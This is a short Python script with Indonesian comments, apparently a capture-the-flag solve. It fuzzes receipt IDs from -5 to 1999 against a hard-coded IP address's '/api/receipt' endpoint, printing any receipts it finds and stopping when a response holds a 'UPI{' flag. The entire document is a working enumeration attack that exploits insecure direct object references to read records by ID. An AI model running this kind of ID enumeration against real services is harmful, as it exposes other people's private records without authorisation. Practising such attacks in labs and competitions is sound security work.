import requests

url = "http://20.212.111.212:5001/api/receipt"

print("Mulai fuzzing ID...")
for i in range(-5, 2000):
    params = {'id': i}
    try:
        response = requests.get(url, params=params)
        data = response.json()
        
        # Cek kalau ada format flag di text response-nya
        if 'UPI{' in str(data):
            print(f"\n[+] JACKPOT! Flag ketemu di ID {i}!")
            print(data)
            break
            
        elif data.get('status') == 'ok' and data.get('message') != 'receipt not found':
            print(f"[*] ID {i} ada isinya: {data.get('message')}")
            
    except Exception as e:
        print(f"Error di ID {i}: {e}")